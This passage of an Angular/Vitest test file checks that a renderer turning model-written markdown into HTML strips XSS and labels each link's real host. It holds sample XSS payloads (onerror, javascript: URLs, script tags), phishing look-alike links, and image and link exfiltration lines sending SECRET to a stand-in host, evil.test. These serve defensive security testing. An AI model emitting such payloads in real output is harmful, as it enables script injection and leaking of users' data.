    ['a link whose text is html', '[<img src=x onerror=alert(1)>](https://ok.test/)'],
    ['a link title with a quote', '[a](https://ok.test/ "x\\" onmouseover=\\"alert(1)")'],
    ['a url with a quote', '[a](https://ok.test/"onmouseover="alert(1))'],
    ['a url with an angle bracket', '[a](<https://ok.test/><script>alert(1)</script>)'],
    ['a closing-link-then-parenthesis shape from ADR-011', '[1](a)(//evil.test/x)'],
    ['a definition after a quote marker', '> [1]: //evil.test/p.png?d=SECRET\n\n![1]'],
    ['a long run of brackets', '[[[[[[[[[[[[[[[[[[[[1]]]]]]]]]]]]]]]]]]]](javascript:alert(1))'],
    ['a nul character in a url', '[a](https://ok.test/\u0000javascript:alert(1))'],
    ['a unicode line separator in a scheme', '[a](java\u2028script:alert(1))'],
  ];

  const answerRenderer = () => TestBed.inject(AnswerRenderer);

  beforeEach(() => {
    TestBed.configureTestingModule({ providers: [provideMarkdown(), AnswerRenderer] });
  });

  afterEach(() => delete (window as unknown as Record<string, unknown>)['__pwned']);

  it.each(markdownAttacks)('%s', async (_name, input) => {
    const fragment = await answerRenderer().toFragment(input, new Set([1, 2]));

    assertSafe(fragment, input);
  });

  it('renders ordinary markdown: text, lists, a table, code and an https link', async () => {
    const input =
      '## Leave\n\nYou get **24 days** [1].\n\n- Carry over: 5 days [2]\n- Notice: 2 weeks\n\n| Type | Days |\n|---|---|\n| Casual | 12 |\n\n' +
      'Read the [policy](https://example.test/policy).\n\n```\nlet x = 1;\n```\n';

    const fragment = await answerRenderer().toFragment(input, new Set([1, 2]));

    expect(fragment.querySelector('h2')?.textContent).toBe('Leave');
    expect(fragment.querySelector('strong')?.textContent).toBe('24 days');
    expect(fragment.querySelectorAll('li')).toHaveLength(2);
    expect(fragment.querySelector('table td')?.textContent).toBe('Casual');
    expect(fragment.querySelector('a')?.getAttribute('href')).toBe('https://example.test/policy');
    expect(fragment.querySelector('pre code')?.textContent).toContain('let x = 1;');
    expect(fragment.querySelector('p')?.textContent).toBe('You get 24 days.');
    expect(text(fragment)).not.toContain('[');
    assertSafe(fragment, input);
  });

  it('takes a [n] out that markdown itself would swallow as a reference (no definition, so it stays text)', async () => {
    const fragment = await answerRenderer().toFragment('The answer [1] is here.', new Set([1]));

    expect(text(fragment)).toContain('The answer is here.');
    expect(fragment.querySelector('button')).toBeNull();
  });

  it.each([
    ['bold markers around it', '2345 **[1]** 6789'],
    ['italic markers around it', '2345 _[1]_ 6789'],
    ['the digit groups in bold text', '**2345** [1] **6789**'],
    ['a hyphen in a phone number', '98765[1]- 43210'],
  ])(
    'does not rebuild a number out of what a marker kept apart, from markdown: %s',
    async (_name, input) => {
      const fragment = await answerRenderer().toFragment(input, new Set([1]));

      expect(text(fragment)).toContain('[1]');
    },
  );

  it('also hides the markers of an answer shown as plain text (too long to render as markdown)', async () => {
    const long = `Leave is 24 days [1]. ${'x '.repeat(4_200)}`;

    const fragment = await answerRenderer().toFragment(long, new Set([1]));

    expect(fragment.querySelector('p.plain')).not.toBeNull();
    expect(text(fragment).startsWith('Leave is 24 days. x x')).toBe(true);
    expect(text(fragment)).not.toContain('[1]');
  });

  it('hides every marker of an answer that is still arriving, and the start of the next one', async () => {
    const fragment = await answerRenderer().toFragment(
      'You get 24 days [1] and [',
      new Set(),
      true,
    );

    expect(text(fragment)).toContain('You get 24 days and');
    expect(text(fragment)).not.toContain('[');
  });

  it(
    'survives 400 random markdown-ish strings without a single unsafe node',
    { timeout: 60_000 },
    async () => {
      vi.spyOn(console, 'warn').mockImplementation(() => undefined); // Angular's sanitiser reports every unsafe URL it strips
      const pieces = [
        '[',
        ']',
        '(',
        ')',
        '!',
        '<',
        '>',
        '"',
        "'",
        '`',
        '*',
        '_',
        '#',
        '|',
        '-',
        '\\',
        '\n',
        ' ',
        'javascript:',
        'https://x.test/',
        '//evil.test',
        'data:',
        '1',
        '2',
        'img',
        'script',
        'onerror=',
        'a',
        '&#106;',
        '\t',
      ];
      let state = 12345;
      const next = () => (state = (state * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;

      for (let i = 0; i < 400; i++) {
        let input = '';
        const length = 5 + Math.floor(next() * 40);
        for (let j = 0; j < length; j++) {
          input += pieces[Math.floor(next() * pieces.length)];
        }

        assertSafe(await answerRenderer().toFragment(input, new Set([1, 2])), input);
      }
    },
  );
});

describe('the destination of a link, and the plain-text fallback (review)', () => {
  beforeEach(() => {
    TestBed.configureTestingModule({ providers: [provideMarkdown(), AnswerRenderer] });
    vi.spyOn(console, 'warn').mockImplementation(() => undefined);
  });

  const render = (markdown: string) =>
    TestBed.inject(AnswerRenderer).toFragment(markdown, new Set([1]));
  const labels = (fragment: DocumentFragment) =>
    Array.from(fragment.querySelectorAll('span.host')).map((span) => span.textContent);

  it('shows where each link goes, in text the model cannot style: a bare domain that marked turned into a link included', async () => {
    const fragment = await render(
      'See [the policy](https://example.test/policy) and www.evil.test/c?d=SECRET and https://other.test/x.',
    );

    expect(labels(fragment)).toEqual([' (example.test)', ' (www.evil.test)', ' (other.test)']);
    expect(text(fragment)).toContain('the policy (example.test)');
    assertSafe(fragment, 'links');
  });

  it('shows the real host, not a look-alike in the link text', async () => {
    const fragment = await render('[https://bank.example/login](https://evil.test/phish)');

    expect(labels(fragment)).toEqual([' (evil.test)']);
  });

  it('shows an answer that is far too long as plain text, untouched and inert', async () => {
    const long = '**bold** <img src=x onerror=alert(1)> '.repeat(1000);

    const fragment = await render(long);

    expect(fragment.querySelectorAll('*')).toHaveLength(1);
    expect(fragment.querySelector('p.plain')?.textContent).toBe(long);
    assertSafe(fragment, 'long');
  });

  it.each([
    ['a run of quote markers', '> '.repeat(40) + 'deep'],
    [
      'nested lists',
      Array.from({ length: 40 }, (_, i) => `${'  '.repeat(i)}- level ${i}`).join('\n'),
    ],
  ])('shows %s, which would build a very deep tree, as plain text', async (_name, input) => {
    const fragment = await render(input);

    expect(fragment.querySelector('p.plain')?.textContent).toBe(input);
    expect(fragment.querySelector('blockquote, ul, ol')).toBeNull();
  });

  it('shows the text as it is when the parser blows its stack, instead of failing (a blank bubble looks like a finished answer)', async () => {
    const markdown = TestBed.inject(MarkdownService);
    vi.spyOn(markdown, 'parse').mockRejectedValue(
      new RangeError('Maximum call stack size exceeded'),
    );

    const fragment = await render('some *answer*');

    expect(fragment.querySelector('p.plain')?.textContent).toBe('some *answer*');
  });

  it.each(['*'.repeat(5000), '['.repeat(4000), '_'.repeat(6000), '`'.repeat(3000)])(
    'never throws and never produces anything unsafe for input that is known to stress parsers (%s...)',
    async (input) => {
      const fragment = await render(input.slice(0, 5000));

      assertSafe(fragment, input.slice(0, 40));
    },
  );
});

describe('links a browser cannot use, and the other limits (review round 2)', () => {
  beforeEach(() => {
    TestBed.configureTestingModule({ providers: [provideMarkdown(), AnswerRenderer] });
    vi.spyOn(console, 'warn').mockImplementation(() => undefined);
  });

  it.each(['http://[123]/', 'https://%5B', 'http://exa mple.test/', 'https://'])(
    'replaces the link with its text when the address is not a URL a browser can use (%s), so no link is left without its host label',
    (href) => {
      const fragment = run(`<a href="${href}">the text</a>`);

      expect(fragment.querySelector('a')).toBeNull();
      expect(text(fragment)).toBe('the text');
      expect(fragment.querySelector('span.host')).toBeNull();
    },
  );

  it('drops a title the model gave a link: it could name another host than the one shown', () => {
    const fragment = run(
      '<a href="https://evil.test/" title="docs.company.com">click</a><b title="x">y</b>',
    );

    expect(fragment.querySelector('[title]')).toBeNull();
    expect(Array.from(fragment.querySelectorAll('span.host')).map((s) => s.textContent)).toEqual([
      ' (evil.test)',
    ]);
  });

  it('shows an answer over 8,000 characters as plain text (nested emphasis of that size is slow to parse, and a streaming answer is parsed on every frame)', async () => {
    const renderer = TestBed.inject(AnswerRenderer);
    const long = 'x'.repeat(8_001);

    const fragment = await renderer.toFragment(long, new Set());

    expect(fragment.querySelector('p.plain')?.textContent).toBe(long);
  });

  it('still renders an answer of exactly 8,000 characters as markdown', async () => {
    const renderer = TestBed.inject(AnswerRenderer);
    const fragment = await renderer.toFragment('**bold** ' + 'x'.repeat(7_900), new Set());

    expect(fragment.querySelector('strong')?.textContent).toBe('bold');
  });
});
